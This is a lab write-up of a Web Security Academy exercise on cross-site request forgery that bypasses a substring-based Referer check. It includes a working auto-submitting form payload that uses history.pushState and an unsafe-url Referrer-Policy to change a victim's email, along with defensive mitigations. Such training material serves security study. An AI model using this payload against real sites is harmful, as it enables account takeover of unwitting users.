# CSRF with Broken Referer Validation

## Vulnerability Name

Cross-site request forgery due to weak Referer validation.

## Description

The email-change endpoint relied on the `Referer` header, but it only checked whether the expected lab host appeared anywhere in the header value. By setting the exploit page URL query string to include the lab host and forcing `Referrer-Policy: unsafe-url`, the browser sent a Referer header that passed validation.

## Exploitation Steps

1. Captured the normal email-change request in Burp Proxy.
2. Used Burp Repeater to confirm a wrong `Referer` failed and a `Referer` containing the lab host in the query string passed.
3. Built the auto-submit form on the PortSwigger exploit server.
4. Added `history.pushState()` and `Referrer-Policy: unsafe-url` so the full exploit URL was sent as the `Referer`.
5. Delivered the exploit to the victim and confirmed the lab banner changed to `Solved`.

## Payloads Used

Exploit response header:

```text
Referrer-Policy: unsafe-url
```

Exploit body:

```html
<script>history.pushState("", "", "/?0a5b002c0476c98c81176603003e00b2.web-security-academy.net")</script>
<form method="POST" action="https://0a5b002c0476c98c81176603003e00b2.web-security-academy.net/my-account/change-email">
<input type="hidden" name="email" value="csrf12-1781519983626@web-security-academy.net">
</form>
<script>document.forms[0].submit();</script>
```

## Mitigation Techniques

- Use synchronizer tokens or signed double-submit tokens instead of Referer checks.
- If Referer validation is used, parse the origin strictly and compare the scheme, host, and port.
- Reject missing or malformed origin signals consistently.
- Prefer the `Origin` header for state-changing requests where available.

## Key Learnings

Substring checks on security headers are brittle. A Referer can contain the expected host in an unrelated query string while still originating from an attacker-controlled site.
